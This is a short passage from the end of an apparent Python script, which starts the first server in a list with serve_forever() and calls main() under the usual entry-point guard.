    servers[0].serve_forever()


if __name__ == "__main__":
    main()
